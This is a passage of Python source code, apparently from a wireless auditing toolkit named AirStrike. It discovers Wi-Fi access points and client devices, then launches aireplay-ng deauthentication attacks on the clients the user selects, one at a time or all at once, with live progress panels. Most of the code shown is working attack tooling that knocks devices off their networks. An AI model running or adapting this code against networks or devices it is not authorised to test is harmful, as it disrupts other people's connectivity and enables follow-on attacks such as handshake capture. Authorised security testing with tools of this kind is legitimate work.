                if action == "8":
                    # Continuous observation until ESSID found (passive)
                    self.prompts.show_info(
                        "Continuous passive observation until ESSID confirmed. "
                        "Press Ctrl+C to stop early."
                    )
                    self.essid_panel.observe(manager, None, stop_on_confirmed=True)
                    continue

                self.prompts.show_error("Invalid ESSID reveal action")
        except KeyboardInterrupt:
            self.prompts.show_info("ESSID reveal finished by user.")
        finally:
            manager.stop_capture()

        report = manager.build_report()
        self.essid_panel.show_report(report)
        try:
            path = report.save()
            self.prompts.show_success(f"Discovery report saved: {path}")
        except Exception as exc:
            self.prompts.show_warning(f"Could not save discovery report: {exc}")
        return report

    def run_passive_analysis(self, selection, clients: List[Client]) -> None:
        """Run deauthentication attack on selected clients using aireplay-ng."""
        print_section_header(self.console, "DEAUTHENTICATION ATTACK")
        
        # Build list of (client_mac, count) from selection
        targets = []
        for item in selection.items:
            client = next((c for c in clients if c.client_id == item.index), None)
            if client:
                targets.append((client.station_mac, item.count))
            else:
                self.prompts.show_warning(f"Client ID {item.index} not found in current list")
        
        if not targets:
            self.prompts.show_error("No valid clients selected")
            return
        
        self.prompts.show_info(f"Target BSSID: {self.selected_network.bssid}")
        self.prompts.show_info(f"Channel: {self.selected_network.channel}")
        self.console.print()
        
        for client_mac, count in targets:
            self.prompts.show_info(f"Target Client: {client_mac} — {count} deauth burst(s) x 64 frames (default: 1)")
        
        # Ask attack mode when multiple clients are targeted
        attack_async = False
        if len(targets) > 1:
            self.console.print()
            self.prompts.show_info(
                f"{len(targets)} clients selected. Choose attack mode:"
            )
            self.console.print("  [cyan]1.[/cyan] Synchronous — one client at a time (sequential)")
            self.console.print("  [cyan]2.[/cyan] Asynchronous — all clients attacked simultaneously")
            answer = self.prompts.get_input("Attack mode", default="1").strip()
            if answer == "2":
                attack_async = True
        
        if not self.prompts.confirm_action("Proceed with deauthentication attack?"):
            self.prompts.show_info("Attack cancelled")
            return
        
        # Ensure we're on the right channel
        import subprocess
        try:
            subprocess.run(["iw", "dev", self.monitor_interface, "set", "channel", str(self.selected_network.channel)], 
                         check=True, capture_output=True)
        except subprocess.CalledProcessError as e:
            self.prompts.show_warning(f"Failed to set channel: {e}")
        
        if attack_async:
            self._run_deauth_async(targets)
        else:
            self._run_deauth_sync(targets)
        
        self.prompts.show_info("Deauthentication attack complete")

    def _build_deauth_args(self, client_mac: str, count: int) -> list:
        """Build the aireplay-ng command for one client.

        aireplay-ng's stdout is fully buffered when piped, which delays the
        "Sending 64 directed DeAuth ..." progress updates until the buffer
        fills.  Run it through 'stdbuf -o0' (unbuffered) when available so
        packet-sending progress is visible in real time.
        """
        args = [
            "aireplay-ng",
            "-0", str(count),  # deauth count
            "-a", self.selected_network.bssid,
            "-c", client_mac,
            self.monitor_interface
        ]
        if shutil.which("stdbuf"):
            return ["stdbuf", "-o0"] + args
        return args

    def _run_deauth_sync(self, targets) -> None:
        """Run deauth attacks sequentially, streaming aireplay-ng output live."""
        import subprocess
        import time as _time
        
        for client_mac, count in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            
            args = self._build_deauth_args(client_mac, count)
            
            try:
                # Run aireplay-ng and stream output
                process = subprocess.Popen(
                    args,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0  # unbuffered
                )
                
                returncode, _ = self._stream_deauth_output(process)
                
                if returncode == 0:
                    self.prompts.show_success(f"Deauth attack on {client_mac} completed")
                else:
                    self.prompts.show_error(f"Deauth attack on {client_mac} failed (exit code: {returncode})")
                    
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                break
            except Exception as e:
                self.prompts.show_error(f"Error running aireplay-ng: {e}")
                break
            
            # Small delay between multiple targets
            import time
            time.sleep(1)

    def _run_deauth_async(self, targets) -> None:
        """Run deauth attacks on all clients simultaneously (parallel processes).

        A live status panel shows the latest aireplay-ng progress update for
        every client at once ("Sending 64 directed DeAuth ... [x|y ACKs]"),
        the same status previously shown per-client in sequential mode.
        """
        import subprocess
        import threading
        
        results = {}  # client_mac -> dict(returncode, lines)
        results_lock = threading.Lock()
        statuses = {client_mac: "starting..." for client_mac, _ in targets}
        statuses_lock = threading.Lock()
        processes = []
        
        # Launch all aireplay-ng processes first, then drain their output
        # in parallel threads.
        for client_mac, count in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            try:
                process = subprocess.Popen(
                    self._build_deauth_args(client_mac, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0
                )
                processes.append((client_mac, process))
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                # Clean up any already-launched processes before returning
                for _, proc in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(f"Error launching aireplay-ng for {client_mac}: {e}")
        
        def render_status_panel():
            text = Text()
            with statuses_lock:
                for client_mac, _count in targets:
                    status = statuses.get(client_mac, "")
                    text.append(f"  {client_mac}  ", style="cyan")
                    text.append(f"{status}\n", style="dim white")
            return text

        class _StatusPanel:
            """Dynamic renderable: rebuilds the panel on every refresh tick."""

            def __rich_console__(self, console, options):
                yield render_status_panel()

        def _drain(client_mac: str, proc) -> None:
            def on_progress(message: str) -> None:
                with statuses_lock:
                    statuses[client_mac] = message

            try:
                returncode, lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=on_progress
                )
                with results_lock:
                    results[client_mac] = {"returncode": returncode, "lines": lines}
            except Exception as e:
                with results_lock:
                    results[client_mac] = {"returncode": -1, "lines": [f"Error: {e}"]}

        threads = []
        for client_mac, process in processes:
            t = threading.Thread(target=_drain, args=(client_mac, process), daemon=True)
            t.start()
            threads.append(t)

        live = Live(
            _StatusPanel(),
            console=self.console,
            refresh_per_second=4,
            auto_refresh=True,
        )
        try:
            live.start()
            for t in threads:
                t.join()
        finally:
            live.stop()
        
        # Report results in original target order
        self.console.print()
        for client_mac, _count in targets:
            result = results.get(client_mac)
            if result is None:
                self.prompts.show_error(f"Deauth attack on {client_mac}: no result")
            elif result["returncode"] == 0:
                self.prompts.show_success(f"Deauth attack on {client_mac} completed")
            else:
                self.prompts.show_error(
                    f"Deauth attack on {client_mac} failed "
                    f"(exit code: {result['returncode']})"
                )
            for line in result.get("lines", []) if result else []:
                self.console.print(f"  [dim]{line}[/dim]")

    def _stream_deauth_output(self, process, stream: bool = True, on_progress=None):
        """Read aireplay-ng output, rendering live status or collecting it.

        aireplay-ng uses \\r-separated progress updates ("Sending 64 directed
        DeAuth ... [x|y ACKs]"); those are rendered as a single live status
        line when ``stream=True``.  When ``stream=False`` the latest progress
        update is passed to ``on_progress`` (for multi-target live panels) and
        returned as a final line.

        Returns (returncode, final_lines).
        """
        import time as _time
        last_status = ""
        last_update = 0.0
        buffer = b""
        final_lines = []
        while True:
            ch = process.stdout.read(1)
            if not ch:
                break
            if ch in (b"\r", b"\n"):
                if buffer.strip():
                    decoded = buffer.decode(errors="replace").strip()
                    if ch == b"\r":
                        if stream:
                            # Progress update: overwrite status line (throttled)
                            last_status = decoded
                            now = _time.time()
                            if now - last_update > 0.25:
                                self.console.print(
                                    f"  [dim]{last_status}[/dim]", end="\r")
                                last_update = now
                        else:
                            # Async mode: publish latest progress update
                            last_status = decoded
                            if on_progress is not None:
                                try:
                                    on_progress(decoded)
                                except Exception:
                                    pass
                    else:
                        final_lines.append(decoded)
                buffer = b""
            else:
                buffer += ch
        if buffer.strip():
            final_lines.append(buffer.decode(errors="replace").strip())
        if last_status:
            if stream:
                self.console.print(f"  [dim]{last_status}[/dim]")
            else:
                final_lines.append(last_status)
        
        process.wait()
        return process.returncode, final_lines

    def print_analysis_results(self, results: dict) -> None:
        """Print packet analysis results."""
        print_section_header(self.console, "ANALYSIS RESULTS")
        
        self.console.print(f"Total Deauth Frames: [bold red]{results['total_deauth']}[/bold red]")
        self.console.print(f"Total Disassoc Frames: [bold red]{results['total_disassoc']}[/bold red]")
        self.console.print(f"Unique Clients Affected: [bold yellow]{results['unique_clients']}[/bold yellow]")
        self.console.print(f"Suspicious Clients: [bold red]{results['suspicious_clients']}[/bold red]")
        self.console.print()

        if results['client_reports']:
            self.console.print("[bold]Client Reports:[/bold]")
            for mac, report in results['client_reports'].items():
                status = "[bold red]SUSPICIOUS[/bold red]" if report.suspicious else "Normal"
                self.console.print(f"  {mac}: Deauth={report.deauth_count}, Disassoc={report.disassoc_count} - {status}")
                
                if report.deauth_events:
                    self.console.print(f"    Deauth reasons: {set(e.reason_code for e in report.deauth_events)}")
                if report.disassoc_events:
                    self.console.print(f"    Disassoc reasons: {set(e.reason_code for e in report.disassoc_events)}")

    def _stop_host_live_scan(self) -> None:
        """Stop host live scan and airodump process (idempotent)."""
        self._host_refresh_running = False
        if hasattr(self, '_host_refresh_thread') and self._host_refresh_thread is not None:
            self._host_refresh_thread.join(timeout=2.0)
        self.host_table.stop_live()
        self.network_scanner.stop_scan()

    def run_global_host_discovery(self, write_output: Optional[Path] = None, channel: Optional[int] = None,
                                 essid_filter: Optional[str] = None, bssid_filter: Optional[str] = None) -> bool:
        """Run global host/client discovery across all networks/channels."""
        print_section_header(self.console, "WIRELESS HOST DISCOVERY", f"Interface: {self.monitor_interface}")

        # Setup UI
        self.host_table.set_interface_info(self.monitor_interface, "MONITOR")
        
        # Determine channels to scan
        channels = [channel] if channel else None
        channel_hop = channel is None

        # Start scan (global - no BSSID filter, captures all clients on all networks)
        try:
            session = self.network_scanner.start_scan(
                interface=self.monitor_interface,
                channel_hop=channel_hop,
                channels=channels,
                update_callback=None,
                write_output=write_output,
            )
        except Exception as e:
            self.prompts.show_error(f"Failed to start scan: {e}")
            return False

        # Validate filters against initial scan data
        # Wait for airodump-ng to populate CSV and find matching networks
        import time
        initial_networks = []
        initial_clients = []
        matching_bssids = set()
        filter_error = None

        # Retry up to 10 times with 1 second delay to allow airodump-ng to capture the specific network
        # This is important because the card might be hopping channels
        max_attempts = 10 if (essid_filter or bssid_filter) else 3
        for attempt in range(max_attempts):
            initial_networks, initial_clients = self.network_scanner.refresh()
            
            matching_bssids = set()
            if essid_filter:
                for net in initial_networks:
                    if net.essid == essid_filter:
                        matching_bssids.add(net.bssid)
            elif bssid_filter:
                for net in initial_networks:
                    if net.bssid == bssid_filter:
                        matching_bssids.add(net.bssid)
                        break
            
            # If we found matches, or if we aren't filtering and found any networks, we're good
            if ( (essid_filter or bssid_filter) and matching_bssids ) or ( not essid_filter and not bssid_filter and initial_networks ):
                break
                
            # Faster sleep (0.5s) since write-interval is now 1s
            # If we have some data but not filtered target, wait less time
            if initial_networks:
                time.sleep(0.5)
            else:
                time.sleep(1.0)

        if essid_filter and not matching_bssids:
            filter_error = f"No access point found with ESSID: {essid_filter}"
        elif bssid_filter and not matching_bssids:
            filter_error = f"No access point found with BSSID: {bssid_filter}"

        if filter_error:
            self._stop_host_live_scan()
            self.prompts.show_error(filter_error)
            return False

        # If filters provided, set filter context in host table
        if essid_filter or bssid_filter:
            matching_aps = len(matching_bssids)
            # Count initial clients matching the filter
            matching_clients = [c for c in initial_clients if c.bssid in matching_bssids]
            self.host_table.set_filter_context(
                essid=essid_filter,
                bssid=bssid_filter,
                matching_aps=matching_aps,
                total_clients=len(matching_clients)
            )
            # Update with filtered initial data so first display is correct
            self.host_table.update_data(matching_clients, initial_networks)
        else:
            # No filters - update with all data
            self.host_table.update_data(initial_clients, initial_networks)

        # Start live display
        self.host_table.start_live(refresh_rate=2.0)

        # Start background refresh thread
        self._host_refresh_running = True
        def host_refresh_loop():
            while self._host_refresh_running:
                networks, clients = self.network_scanner.refresh()
                # Apply filtering if specified
                if essid_filter or bssid_filter:
                    # Build BSSID set from networks matching filter
                    filter_bssids = set()
                    if essid_filter:
                        for net in networks:
                            if net.essid == essid_filter:
                                filter_bssids.add(net.bssid)
                    elif bssid_filter:
                        for net in networks:
                            if net.bssid == bssid_filter:
                                filter_bssids.add(net.bssid)
                                break
                    # Filter clients by matching BSSIDs
                    filtered_clients = [c for c in clients if c.bssid in filter_bssids]
                    # Update filter context with current counts
                    self.host_table.set_filter_context(
                        essid=essid_filter,
                        bssid=bssid_filter,
                        matching_aps=len(filter_bssids),
                        total_clients=len(filtered_clients)
                    )
                    self.host_table.update_data(filtered_clients, networks)
                else:
                    self.host_table.update_data(clients, networks)
                time.sleep(0.5)  # matches airodump-ng --write-interval 1 (refresh more frequently)
        
        import threading
        self._host_refresh_thread = threading.Thread(target=host_refresh_loop, daemon=True)
        self._host_refresh_thread.start()

        scan_active = True  # True = scan running; False = stopped by Ctrl+C

        try:
            # Wait for user selection
            while True:
                self.host_table.print_selection_prompt(multi=True)
                
                # Refresh data only while scan is active (background thread handles updates)
                if scan_active:
                    networks, clients = self.network_scanner.refresh()
                    # Apply filtering if specified
                    if essid_filter or bssid_filter:
                        # Build BSSID set from networks matching filter
                        filter_bssids = set()
                        if essid_filter:
                            for net in networks:
                                if net.essid == essid_filter:
                                    filter_bssids.add(net.bssid)
                        elif bssid_filter:
                            for net in networks:
                                if net.bssid == bssid_filter:
                                    filter_bssids.add(net.bssid)
                                    break
                        # Filter clients by matching BSSIDs
                        filtered_clients = [c for c in clients if c.bssid in filter_bssids]
                        # Update filter context with current counts
                        self.host_table.set_filter_context(
                            essid=essid_filter,
                            bssid=bssid_filter,
                            matching_aps=len(filter_bssids),
                            total_clients=len(filtered_clients)
                        )
                        self.host_table.update_data(filtered_clients, networks)
                    else:
                        self.host_table.update_data(clients, networks)
                
                try:
                    choice = self.prompts.get_input("", default="")
                except EOFError:
                    # Ctrl+D = quit entirely
                    break
                except KeyboardInterrupt:
                    # Ctrl+C handling
                    if scan_active:
                        # First Ctrl+C: stop scan, freeze table, re-prompt
                        self.prompts.show_info("Scan stopped. Enter host ID(s) from the table above (or 'q' to quit).")
                        self._stop_host_live_scan()
                        scan_active = False
                        continue
                    else:
                        # Second Ctrl+C: quit discovery
                        break
                
                if choice.lower() in ('q', 'quit', 'exit'):
                    break
                
                # Empty input just refreshes (don't quit)
                if choice == '':
                    continue
                
                # Handle -show command (AP-centered ESSID reveal on host's network)
                if self.handle_show_command(choice):
                    continue
                
                # Use frozen host table data (works after scan stops)
                clients = list(self.host_table.clients)

                if not clients:
                    self.prompts.show_info("No hosts found yet. Waiting...")
                    continue
                
                from airstrike.core.selection_parser import SelectionParser
                parser = SelectionParser(max_index=len(clients))
                result = parser.parse_client_selection(choice, len(clients))
                
                if result.valid:
                    self.host_table.print_confirmation(result, 
                        lambda idx: next((c.station_mac for c in clients if c.client_id == idx), f"Host {idx}"))
                    
                    if self.prompts.confirm_action("Proceed with deauth attack on selected hosts?"):
                        # Launch deauth attack on selected hosts
                        self.run_deauth_on_hosts(result, clients)
                        break
                else:
                    self.prompts.show_error(result.error)
                    
        finally:
            # Ensure scan is stopped
            if scan_active:
                self._stop_host_live_scan()
            else:
                self._stop_host_live_scan()

        return True

    def run_deauth_on_hosts(self, selection_result, clients: List) -> None:
        """Run deauth attack on selected hosts from global discovery."""
        selected_clients = []
        for item in selection_result.items:
            for client in clients:
                if client.client_id == item.index:
                    selected_clients.append((client, item.count))
                    break
        
        if not selected_clients:
            self.prompts.show_error("No valid hosts selected")
            return
        
        # Build BSSID -> channel mapping from host_table networks
        bssid_to_channel = {}
        for net in self.host_table.networks:
            bssid_to_channel[net.bssid.upper()] = net.channel
        
        # Build target list: (client_mac, bssid, count, channel)
        targets = []
        for client, count in selected_clients:
            channel = bssid_to_channel.get(client.bssid.upper(), 0)
            targets.append((client.station_mac, client.bssid, count, channel))
        
        # Prompt for sync vs async execution
        self.console.print()
        self.console.print("[bold]Multi-target deauth execution mode:[/bold]")
        self.console.print("  [cyan]1.[/cyan] Synchronous (sequential) - one target at a time")
        self.console.print("  [cyan]2.[/cyan] Asynchronous (parallel) - all targets simultaneously with live status")
        
        try:
            choice = self.prompts.get_input("Select mode (1/2)", default="2")
        except (KeyboardInterrupt, EOFError):
            return
        
        async_mode = choice != "1"
        
        if not self.prompts.confirm_action("Proceed with deauthentication attack?"):
            self.prompts.show_info("Attack cancelled")
            return
        
        if async_mode:
            self._run_deauth_async_hosts(targets)
        else:
            self._run_deauth_sync_hosts(targets)

    def _build_deauth_args_hosts(self, client_mac: str, bssid: str, count: int) -> list:
        """Build the aireplay-ng command for one client (host discovery flow).
        
        Uses stdbuf -o0 for unbuffered output when available so
        packet-sending progress is visible in real time.
        """
        args = [
            "aireplay-ng",
            "-0", str(count),  # deauth count
            "-a", bssid,
            "-c", client_mac,
            self.monitor_interface
        ]
        if shutil.which("stdbuf"):
            return ["stdbuf", "-o0"] + args
        return args

    def _run_deauth_sync_hosts(self, targets) -> None:
        """Run deauth attacks sequentially, streaming aireplay-ng output live."""
        import subprocess
        import time
        
        for client_mac, bssid, count, channel in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            
            # Set channel before deauth
            if channel > 0:
                self._set_channel(channel)
            
            args = self._build_deauth_args_hosts(client_mac, bssid, count)
            
            try:
                # Run aireplay-ng and stream output
                process = subprocess.Popen(
                    args,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0  # unbuffered
                )
                
                returncode, _ = self._stream_deauth_output(process)
                
                if returncode == 0:
                    self.prompts.show_success(f"Deauth attack on {client_mac} completed")
                else:
                    self.prompts.show_error(f"Deauth attack on {client_mac} failed (exit code: {returncode})")
                    
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                break
            except KeyboardInterrupt:
                self.console.print("\n[yellow]Attack interrupted by user[/yellow]")
                # Ensure the process is terminated
                try:
                    process.terminate()
                    process.wait(timeout=2)
                except Exception:
                    pass
                break
            except Exception as e:
                self.prompts.show_error(f"Error running aireplay-ng: {e}")
                break
            
            # Small delay between multiple targets
            time.sleep(1)

    def _run_deauth_async_hosts(self, targets) -> None:
        """Run deauth attacks on all clients simultaneously (parallel processes).
        
        A live status panel shows the latest aireplay-ng progress update for
        every client at once ("Sending 64 directed DeAuth ... [x|y ACKs]"),
        the same status previously shown per-client in sequential mode.
        """
        import subprocess
        import threading
        
        results = {}  # client_mac -> dict(returncode, lines)
        results_lock = threading.Lock()
        statuses = {client_mac: "starting..." for client_mac, _, _, _ in targets}
        statuses_lock = threading.Lock()
        processes = []
        
        # Launch all aireplay-ng processes first
        for client_mac, bssid, count, channel in targets:
            self.prompts.show_info(f"Launching deauth attack on {client_mac} ({count} packets)...")
            try:
                # Set channel before deauth
                if channel > 0:
                    self._set_channel(channel)
                
                process = subprocess.Popen(
                    self._build_deauth_args_hosts(client_mac, bssid, count),
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    bufsize=0
                )
                processes.append((client_mac, process, channel))
            except FileNotFoundError:
                self.prompts.show_error("aireplay-ng not found. Install aircrack-ng package.")
                # Clean up any already-launched processes before returning
                for _, proc, _ in processes:
                    proc.terminate()
                return
            except Exception as e:
                self.prompts.show_error(f"Error launching aireplay-ng for {client_mac}: {e}")
        
        def render_status_panel():
            text = Text()
            with statuses_lock:
                for client_mac, _, channel in targets:
                    status = statuses.get(client_mac, "")
                    text.append(f"  {client_mac} (ch {channel})  ", style="cyan")
                    text.append(f"{status}\n", style="dim white")
            return text

        class _StatusPanel:
            """Dynamic renderable: rebuilds the panel on every refresh tick."""
            def __rich_console__(self, console, options):
                yield render_status_panel()

        def _drain(client_mac: str, proc, channel) -> None:
            def on_progress(message: str) -> None:
                with statuses_lock:
                    statuses[client_mac] = message

            try:
                returncode, lines = self._stream_deauth_output(
                    proc, stream=False, on_progress=on_progress
                )
                with results_lock:
                    results[client_mac] = {"returncode": returncode, "lines": lines}
            except Exception as e:
                with results_lock:
                    results[client_mac] = {"returncode": -1, "lines": [f"Error: {e}"]}

        threads = []
        for client_mac, process, channel in processes:
            t = threading.Thread(target=_drain, args=(client_mac, process, channel), daemon=True)
            t.start()
            threads.append(t)

        live = Live(
            _StatusPanel(),
            console=self.console,
            refresh_per_second=4,
            auto_refresh=True,
        )
        try:
            live.start()
            for t in threads:
                t.join()
        except KeyboardInterrupt:
            # User pressed Ctrl+C - terminate all processes
            self.console.print("\n[yellow]Attack interrupted by user[/yellow]")
            for _, proc, _ in processes:
                try:
                    proc.terminate()
                except Exception:
                    pass
            # Wait for threads to finish
            for t in threads:
                t.join(timeout=2)
        finally:
            live.stop()
        
        # Report results
        self.console.print()
        for client_mac, _, _, _ in targets:
            result = results.get(client_mac, {"returncode": -1, "lines": []})
            if result["returncode"] == 0:
                self.prompts.show_success(f"{client_mac}: Deauth attack completed")
            else:
                self.prompts.show_error(f"{client_mac}: Failed (exit code {result['returncode']})")
                for line in result.get("lines", [])[-5:]:
                    self.console.print(f"  [dim]{line}[/dim]")

    def _set_channel(self, channel: int) -> bool:
        """Set the monitor interface to the specified channel."""
        import subprocess
        try:
            result = subprocess.run(
                ["iw", "dev", self.monitor_interface, "set", "channel", str(channel)],
                capture_output=True,
                timeout=5
            )
            if result.returncode == 0:
                self.console.print(f"[dim]Set channel to {channel}[/dim]")
                return True
            else:
                self.prompts.show_warning(f"Failed to set channel {channel}: {result.stderr.decode().strip()}")
                return False
        except Exception as e:
            self.prompts.show_warning(f"Error setting channel {channel}: {e}")
            return False

    def cleanup(self) -> None:
        """Cleanup resources."""
        self.console.print("\n[cyan]Cleaning up...[/cyan]")
        
        # Stop monitor mode
        if self.monitor_interface and self.selected_interface:
            self.monitor_manager.stop_monitor_mode(self.selected_interface.name)
            self.prompts.show_success(f"Monitor mode stopped on {self.selected_interface.name}")

        # Cleanup processes
        self.process_manager.cleanup_all()
        
        # Run global cleanup
        run_cleanup()
        
        self.prompts.show_success("Cleanup complete")


def create_parser() -> argparse.ArgumentParser:
    """Create command line argument parser."""
    parser = argparse.ArgumentParser(
        prog="airstrike",
        description="AirStrike - Kali Linux Wireless Security Auditing Toolkit",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  sudo airstrike listwifi              # Start network discovery
  sudo airstrike listwifi wlan0        # Auto-enable monitor mode on wlan0
  sudo airstrike listhosts wlan0 -c 6  # Discover hosts on channel 6
  sudo airstrike listclients -i wlan0mon --write hosts.csv
  airstrike --check-tools              # Check tool availability
  airstrike --version                  # Show version
        """
    )
    
    parser.add_argument(
        "--version",
        action="version",
        version="AirStrike 1.0.0"
    )
    
    parser.add_argument(
        "--check-tools",
        action="store_true",
        help="Check availability of required tools and exit"
    )
    
    subparsers = parser.add_subparsers(dest="command", help="Available commands")
    
    # listwifi command (with alias listwifis)
    listwifi_parser = subparsers.add_parser(
        "listwifi",
        aliases=["listwifis"],
        help="Discover wireless networks (APs)"
    )
    listwifi_parser.add_argument(
        "interface_pos",
        nargs="?",
        metavar="INTERFACE",
        help="Wireless interface (e.g., wlan0 or wlan0mon). If managed, auto-enables monitor mode without prompt."
    )
    listwifi_parser.add_argument(
        "--kill",
        action="store_true",
        help="Run 'airmon-ng check kill' before starting monitor mode"
    )
    listwifi_parser.add_argument(
        "--interface", "-i",
        dest="interface_opt",
        metavar="INTERFACE",
        help="Wireless interface to use (alternative to positional argument)"
    )
    listwifi_parser.add_argument(
        "--channel", "-c",
        type=int,
        help="Specific channel to scan (default: hop all channels)"
    )
    listwifi_parser.add_argument(
        "--no-client-scan",
        action="store_true",
        help="Skip client discovery phase"
    )
    listwifi_parser.add_argument(
        "--write", "-w",
        metavar="FILE",
        help="Write scan results to CSV file (default: no persistent output)"
    )
    
    # listhosts command (with alias listclients)
    listhosts_parser = subparsers.add_parser(
        "listhosts",
        aliases=["listclients"],
        help="Discover wireless client devices (stations/hosts) across all networks"
    )
    listhosts_parser.add_argument(
        "interface_pos",
        nargs="?",
        metavar="INTERFACE",
        help="Wireless interface (e.g., wlan0 or wlan0mon). If managed, auto-enables monitor mode without prompt."
    )
    listhosts_parser.add_argument(
        "--kill",
        action="store_true",
        help="Run 'airmon-ng check kill' before starting monitor mode"
    )
    listhosts_parser.add_argument(
        "--interface", "-i",
        dest="interface_opt",
        metavar="INTERFACE",
        help="Wireless interface to use (alternative to positional argument)"
    )
    listhosts_parser.add_argument(
        "--channel", "-c",
        type=int,
        help="Specific channel to scan (default: hop all channels)"
    )
    listhosts_parser.add_argument(
        "--write", "-w",
        metavar="FILE",
        help="Write scan results to CSV file (default: no persistent output)"
    )
    # Filtering arguments (mutually exclusive)
    filter_group = listhosts_parser.add_mutually_exclusive_group()
    filter_group.add_argument(
        "--essid", "-e",
        metavar="ESSID",
        help="Filter hosts by access point ESSID (exact match)"
    )
    filter_group.add_argument(
        "--bssid", "-b",
        metavar="BSSID",
        help="Filter hosts by access point BSSID (exact match, case-insensitive)"
    )
    
    return parser


def cmd_check_tools(args) -> int:
    """Check tools command."""
    console = Console()
    print_banner(console)
    
    detector = detect_tools()
    console.print(detector.get_summary())
    console.print()
    
    if detector.all_available():
        console.print("[bold green]All required tools are available![/bold green]")
        return 0
    else:
        console.print("[bold red]Missing tools detected:[/bold red]")
        console.print(detector.get_install_guidance())
        return 1


def cmd_listwifi(args) -> int:
    """List WiFi networks command."""
    app = AirStrikeApp()
    app.kill_conflicts = args.kill
    
    if not app.initialize():
        return 1
    
    try:
        # Detect interfaces
        interfaces = app.detect_interfaces()
        if not interfaces:
            return 1
        
        # Determine interface from positional or --interface argument
        interface_name = getattr(args, 'interface_opt', None) or getattr(args, 'interface_pos', None)
        
        # Setup interface
        if interface_name:
            iface = app.interface_manager.get_interface_by_name(interface_name)
            if not iface:
                app.prompts.show_error(f"Interface {interface_name} not found")
                return 1
            # Direct setup without confirmation prompts
            if not app.setup_interface_direct(interface_name, auto_confirm=True):
                return 1
        else:
            # Select and setup interface with prompts
            if not app.select_and_setup_interface(interfaces, auto_confirm=False):
                return 1
        
        # Parse write output path if specified
        write_output = None
        if args.write:
            write_output = Path(args.write)
        
        # Parse channel if specified
        channel = args.channel if hasattr(args, 'channel') and args.channel else None
        
        # Run network discovery
        if not app.run_network_discovery(write_output=write_output, channel=channel):
            return 1
        
        # AP client-monitoring session if a monitoring command was entered
        monitor_cmd = app.pending_monitor_command
        if monitor_cmd is not None and monitor_cmd.is_monitoring:
            app.run_client_monitoring(monitor_cmd)
        elif not args.no_client_scan:
            # Run client discovery (unless skipped)
            app.run_client_discovery()
        
        return 0
        
    except KeyboardInterrupt:
        app.console.print("\n[yellow]Interrupted by user[/yellow]")
        return 130
    except Exception as e:
        logger.exception("Unhandled error")
        app.prompts.show_error(f"Unexpected error: {e}")
        return 1
    finally:
        app.cleanup()


def cmd_listhosts(args) -> int:
    """List wireless hosts/clients command (global discovery)."""
    from airstrike.core.validation import validate_mac_address
    
    app = AirStrikeApp()
    app.kill_conflicts = args.kill
    
    if not app.initialize():
        return 1
    
    # Validate and normalize BSSID if provided
    bssid_filter = None
    if getattr(args, 'bssid', None):
        try:
            bssid_filter = validate_mac_address(args.bssid)
        except ValueError as e:
            app.prompts.show_error(str(e))
            return 1
    
    essid_filter = getattr(args, 'essid', None)
    
    try:
        # Detect interfaces
        interfaces = app.detect_interfaces()
        if not interfaces:
            return 1
        
        # Determine interface from positional or --interface argument
        interface_name = getattr(args, 'interface_opt', None) or getattr(args, 'interface_pos', None)
        
        # Setup interface
        if interface_name:
            iface = app.interface_manager.get_interface_by_name(interface_name)
            if not iface:
                app.prompts.show_error(f"Interface {interface_name} not found")
                return 1
            # Direct setup without confirmation prompts
            if not app.setup_interface_direct(interface_name, auto_confirm=True):
                return 1
        else:
            # Select and setup interface with prompts
            if not app.select_and_setup_interface(interfaces, auto_confirm=False):
                return 1
        
        # Parse write output path if specified
        write_output = None
        if args.write:
            write_output = Path(args.write)
        
        # Parse channel if specified
        channel = args.channel if hasattr(args, 'channel') and args.channel else None
        
        # Run global host discovery with filters
        if not app.run_global_host_discovery(
            write_output=write_output, 
            channel=channel,
            essid_filter=essid_filter,
            bssid_filter=bssid_filter
        ):
            return 1
        
        return 0
        
    except KeyboardInterrupt:
        app.console.print("\n[yellow]Interrupted by user[/yellow]")
        return 130
    except Exception as e:
        logger.exception("Unhandled error")
        app.prompts.show_error(f"Unexpected error: {e}")
        return 1
    finally:
        app.cleanup()


def cmd_interactive_menu() -> int:
    """No command given: offer an interactive command menu instead of help."""
    from airstrike.ui.banner import print_banner

    console = Console()
    print_banner(console)
    console.print("[bold]Choose an operation:[/bold]")
    console.print("  [cyan]1.[/cyan] listwifi   — Discover wireless networks (APs)")
    console.print(
        "  [cyan]2.[/cyan] listhosts  — Discover wireless client devices "
        "(stations/hosts) across all networks"
    )
    console.print("  [cyan]q.[/cyan] Quit")

    parser = create_parser()
    while True:
        try:
            choice = console.input(
                "\n[bold cyan]Select an option [1/2/q]:[/bold cyan] "
            ).strip().lower()
        except (KeyboardInterrupt, EOFError):
            console.print()
            return 0

        if choice in ("q", "0", "quit", "exit"):
            return 0
        if choice == "1":
            return cmd_listwifi(parser.parse_args(["listwifi"]))
        if choice == "2":
            return cmd_listhosts(parser.parse_args(["listhosts"]))
        console.print("[red]Invalid option — choose 1, 2 or q[/red]")


def main() -> int:
    """Main entry point."""
    parser = create_parser()
    args = parser.parse_args()

    if args.check_tools:
        return cmd_check_tools(args)

    if args.command in ("listwifi", "listwifis"):
        return cmd_listwifi(args)

    if args.command in ("listhosts", "listclients"):
        return cmd_listhosts(args)

    # No command specified: interactive menu
    return cmd_interactive_menu()


if __name__ == "__main__":
    sys.exit(main())